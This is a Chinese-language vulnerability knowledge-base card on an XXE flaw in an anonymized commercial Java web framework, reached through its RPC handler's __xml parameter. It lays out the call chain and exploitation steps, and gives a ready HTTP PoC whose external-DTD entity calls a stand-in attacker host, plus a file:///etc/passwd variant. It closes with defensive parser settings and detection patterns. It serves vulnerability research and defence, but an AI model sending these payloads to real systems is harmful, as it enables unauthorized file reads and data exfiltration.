---
id: web-generic-xxe-java-web-framework-rpc-xml-param-xxe
title: 商业 Java 展现框架 RPC 处理链：查询串 __rpc=true 进入 doRPCFilter 后，请求参数 __xml 前置 XML 声明交 XmlBuilder.buildDocument 解析，未禁外部实体构成 XXE
type: scenario
domain: web
path: web/generic/xxe
technique: rpc-xml-request-param-doctype-external-entity-xxe
tags:
- xxe
- java
- web-framework
- rpc
- xml
- doctype
- external-entity
- blind-xxe
- oob
- parameter-parsing
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1476
  verified_at: '2026-12-21T15:15:16+08:00'
  notes: 已对照原文与图 01 核对：入口 Filter 读取查询串 __rpc 置位并在 __rpc=true 时进入 doRPCFilter、按 __type 选 UpdateData/LoadData/Base RPCHandler（三者继承 AbstractRPCHandler，图 01）、AbstractRPCHandler.init 将 __xml 拼在 XML 声明后交 XmlFactory.createXmlBuilder().buildDocument 且无禁用 DOCTYPE/外部实体配置、原文外部 DTD PoC 请求均与原文源码一致；框架/厂商/作者标识已匿名为占位符（卡内无产品名），PoC 为脱敏精简版；__viewInstanceId 前置为代码路径推断；原文未给受影响版本，未设 affected_versions；dedup=new
url: /docs/web/generic/xxe/web-generic-xxe-java-web-framework-rpc-xml-param-xxe/
draft: false
kb_aliases:
- 框架 RPC 接口 __xml 参数 XXE
- __rpc=true 触发 XXE
- AbstractRPCHandler __xml 解析 XXE
- 请求参数拼 XML 声明后 buildDocument XXE
- Java 展现框架 RPC 盲 XXE
- doRPCFilter __xml 外部实体
---

## 一句话结论

某商业 Java Web 展现框架（V5 代，配套 Eclipse 集成开发平台）在入口 Filter 中根据查询串 `__rpc=true` 把请求导入 RPC 处理链；RPC 处理器初始化时把请求参数 `__xml` 直接拼在 `<?xml version="1.0"?>` 之后交给 `XmlFactory.createXmlBuilder().buildDocument(...)` 解析，全程未禁用 DOCTYPE/外部实体，攻击者用 `__xml=<!DOCTYPE rpc [<!ENTITY % remote SYSTEM "http://attacker/evil.dtd">%remote;]>...` 即可触发外部实体解析（原文以外部 DTD 带外方式构造盲 XXE 请求）。

## 原理

- **入口 Filter**：`web.xml` 把框架入口 Filter（默认委托 `FilterHandle`，可用 init-param `impl` 换实现类）映射到 `/*`。`FilterHandle.doFilter` 取 `request.getQueryString()` 交给 `parseQueryString(qs)`，按 `&` 切分后识别参数名 `__rpc`（值 `true`）与 `__rpcAgent` 并置位；`isRPC` 为真且请求属性 `...view.rpc.processed` 尚未置位时走 `doRPCFilter`。
- **选处理器**：`doRPCFilter` 调 `RPCHelper.getHandler(req)`，读取参数 `__type`：`updateData` 实例化 `UpdateDataRPCHandler`，`loadData` 实例化 `LoadDataRPCHandler`，其它值实例化 `BaseRPCHandler`；三者都继承 `AbstractRPCHandler`。
- **解析 sink**：随后 `handler.init(req)` 进入 `AbstractRPCHandler.init`：`String xml = request.getParameter("__xml"); ... XmlBuilder builder = XmlFactory.createXmlBuilder(); this.xmlDocument = builder.buildDocument("<?xml version=\"1.0\"?>" + xml);`。这里只前置了 XML 声明，没有对解析器设置 `disallow-doctype-decl`、没有关闭 `external-general-entities`/`external-parameter-entities`、也没有禁用外部 DTD 加载，所以文档里的 `<!DOCTYPE ... [<!ENTITY ...>]>` 仍会展开外部实体——这就是 XXE 成立的原因。
- **前置条件代码**：`AbstractRPCHandler.init` 在解析 `__xml` 之前先用 `__viewInstanceId` 调 `ViewModelManager.getViewModelInfo/viewModel`，因此需要一个已存在的视图实例 ID，否则在到达解析前就抛错。
- **参数来源**：`request.getParameter("__xml")` 同时读取查询串与 `application/x-www-form-urlencoded` 请求体，所以 `__xml` 可放在 POST body；而 `parseQueryString` 只解析查询串，`__rpc=true` 必须出现在 URL 查询串里。
- **原文验证边界**：文章通过源码审计定位到 sink 与调用链并给出构造请求，但未展示 `XmlFactory` 实现（是否内部加固）和外部 DTD 回调/回显截图，故 confidence 记 medium。

## 触发条件

- 目标为使用该商业 Java 展现框架的 Web 应用，入口 Filter 按默认映射 `/*`（`FilterHandle`）。
- 任意命中该 Filter 的 URL 查询串带 `__rpc=true`（`parseQueryString` 只解析 `getQueryString()`）。
- 请求中能提供框架可识别的 `__viewInstanceId`（原文 PoC 形如 `<视图名>~<ViewModel 实现类全名>`，如 `helloWorld~com.<vendor>.<fw>.view.impl.DynaViewModel`）。
- 无需登录（原文 PoC 未携带认证信息）。
- 仅用于授权测试与防守研究。

## 利用步骤

1. 探测目标：请求 URL 以 `.d` 结尾的接口并带 `__rpc=true`，观察是否返回 `text/xml` 的 RPC 响应，以判断为该框架。
2. 获取一个有效的 `__viewInstanceId`（可从页面脚本/已有请求参数或错误信息中得到）。
3. 在攻击者服务器准备外部 DTD（盲 XXE 带外，或利用报错回显文件内容）。
4. 发送 POST（`application/x-www-form-urlencoded`）：URL 带 `?__rpc=true`，body 携带 `__type=updateData&__viewInstanceId=<...>&__xml=<!DOCTYPE rpc [<!ENTITY % remote SYSTEM "http://attacker/evil.dtd">%remote;]>...<rpc transaction="10">...</rpc>`。
5. 观察攻击者侧 HTTP/DNS 日志确认解析器加载了外部 DTD/实体；若响应或错误信息回显解析结果，也可用 `file://` 实体直接读本地文件。

## PoC

按原文 PoC 整理的脱敏请求（URL、类名含框架标识处已脱敏为占位符，外链域名替换为 attacker，数据集字段有精简）：

```http
POST /<app>/<fw>/<controller>.RPC.d?__rpc=true HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 756
Connection: close

__type=updateData&__viewInstanceId=helloWorld~com.<vendor>.<fw>.view.impl.DynaViewModel&__xml=<!DOCTYPE+rpc+[<!ENTITY+%25+remote+SYSTEM+"http://attacker/evil.dtd">%25remote%3b]><rpc+transaction%3d"10"><def><dataset+type%3d"wrapper"+id%3d"datasetEmployee"><f+name%3d"employee_id"></f><f+name%3d"employee_name"></f></dataset></def><data><rs+dataset%3d"datasetEmployee"><r+id%3d"10138"+state%3d"insert"><n><v>2222</v></n></r></rs></data></rpc>&1507876215851
```

- 载荷要点：`__xml` 的根节点是可被后续 RPC 逻辑接受的 `<rpc transaction="10">`（`<def>` 定义数据集、`<data>` 提交更新），DOCTYPE 里用参数实体 `%remote` 请求外部 DTD——这是典型的盲 XXE 带外验证；`%25` 是 URL 编码后的 `%`。
- 若解析结果有回显，可改成 `<!ENTITY xxe SYSTEM "file:///etc/passwd">` 并在 `<ps>` 参数节点的 name/content 中引用 `&xxe;`，把文件内容带入参数值或异常信息。

## 变体与关联

- `__type=updateData` / `loadData` / 其它值分别进入不同子类处理器，但都会先执行 `AbstractRPCHandler.init` 解析 `__xml`，入口一致。
- 入口只依赖查询串 `__rpc=true`，与具体控制器名无关；命中 `/*` Filter 的任意 URL 都能进入该分支。
- `FilterHandle.doFilter` 对以 `!$$` 结尾的查询串走响应缓存分支，不会进入 RPC 解析。
- 同模式（请求参数被拼进 XML 后交默认配置解析器）可迁移到其它 Java 框架/组件，参见 web/generic/xxe 下 Spring Data XmlBeam、dom4j parseText 等卡。
- 边界：若部署中 `XmlFactory` 创建的解析器显式设置了 `disallow-doctype-decl` 或关闭了外部实体，则不可利用；原文未展示 `XmlFactory` 实现。

## 检测与防御

- 防御：解析外部 XML 时设置 `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`，或关闭外部一般/参数实体并开启 `XMLConstants.FEATURE_SECURE_PROCESSING`；对 `__xml` 参数做大小限制与白名单。
- 检测：WAF/访问日志中出现 `__rpc=true` 且请求体含 `<!DOCTYPE`、`<!ENTITY`、`%remote`、外链 SYSTEM 的请求；主机侧对非常见外域的 DNS/HTTP 出站请求。
- 排查：检索应用访问日志中的 `__rpc=`/`__xml=` 参数，评估暴露面。
